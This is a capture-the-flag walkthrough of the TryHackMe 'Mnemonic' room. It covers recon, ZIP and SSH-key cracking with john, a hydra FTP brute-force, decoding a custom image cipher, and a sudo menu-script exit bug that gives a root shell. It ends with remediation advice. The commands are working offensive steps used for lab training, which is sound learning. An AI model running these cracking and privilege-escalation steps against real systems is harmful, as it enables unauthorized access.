# Mnemonic - TryHackMe (Medium)

**Techniques:** ZIP cracking, FTP brute-force, SSH key passphrase cracking,
custom mnemonic/image decryption, sudo script exit-flow bug

## Overview

Backup zip leaks a note, note leads to FTP creds, FTP has an SSH key,
key's passphrase doubles as login. From there a custom "mnemonic" encoding
decodes into a second user's password, and a sudo-allowed menu script has
a broken exit prompt that drops straight into a root shell.

## Recon

```bash
nmap -sC -sV -Pn -p- 10.113.155.152
```

```
21/tcp   ftp     vsftpd 3.0.3
80/tcp   http    Apache 2.4.29
1337/tcp ssh     OpenSSH 7.6p1
```

`robots.txt` disallows `/webmasters/*`, basically pointing right at it.

```bash
gobuster dir -u http://10.113.155.152/webmasters -w /usr/share/wordlists/dirb/common.txt
```

```
backups/  → empty index, worth a deeper scan
```

```bash
dirsearch -u http://10.113.155.152/webmasters/backups -x 400-405
```

```
backups.zip
```

## Cracking the Zip

```bash
zip2john backups.zip > zip_hash.txt
john --wordlist=~/Downloads/rockyou.txt zip_hash.txt
unzip backups.zip
cat backups/note.txt
```

```
@vill
James new ftp username: ftpuser
```

## FTP → SSH Key

```bash
hydra -l ftpuser -P ~/Downloads/rockyou.txt ftp://10.113.155.152 -s 21 -vv
```

Found creds, logged in, grabbed `id_rsa` and `not.txt` from `data-4/`.

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=~/Downloads/rockyou.txt id_rsa.hash
ssh -i id_rsa james@10.113.155.152 -p 1337
```

Passphrase doubles as the login password. Shell as `james`.

## Mnemonic Decryption → condor

```
noteforjames.txt  → hints at an image-based "Mnemonic" encryption
6450.txt          → long numeric strings (phone-keypad style)
```

```bash
git clone https://github.com/MustafaTanguner/Mnemonic.git
cd Mnemonic
```

Patch needed first (Python chokes on long int-to-string conversion):

```python
import sys
sys.set_int_max_str_digits(10000)
```

Run it with the image as the key and `6450.txt` as input, out comes a
password. That logs in as `condor`.

## Privesc: Broken Exit Prompt

```bash
sudo -l
```

```
(ALL : ALL) /usr/bin/python3 /bin/examplecode.py
```

The script's a little text menu. Option 5 ("root shell spawn") is a fake,
does nothing. The real bug is in option 0 (quit): answering the "are you
sure?" prompt with anything other than a clean yes/no (a single dot works)
breaks out into a root shell instead of exiting.

```bash
sudo python3 /bin/examplecode.py
# Select: 0
# are you sure you want to quit ? yes : .
```

```
Running..../bin/bash
root@mnemonic:/etc# cat /root/root.txt
THM{[REDACTED]}
```

## Fix It

- Don't expose backup archives over HTTP, and don't trust `robots.txt` to
  hide anything.
- Strong passwords/passphrases everywhere, this chain was mostly cracking.
- Custom encoding isn't encryption. Use the real thing.
- Sanitize input in any script run via sudo, especially "harmless" exit
  prompts.
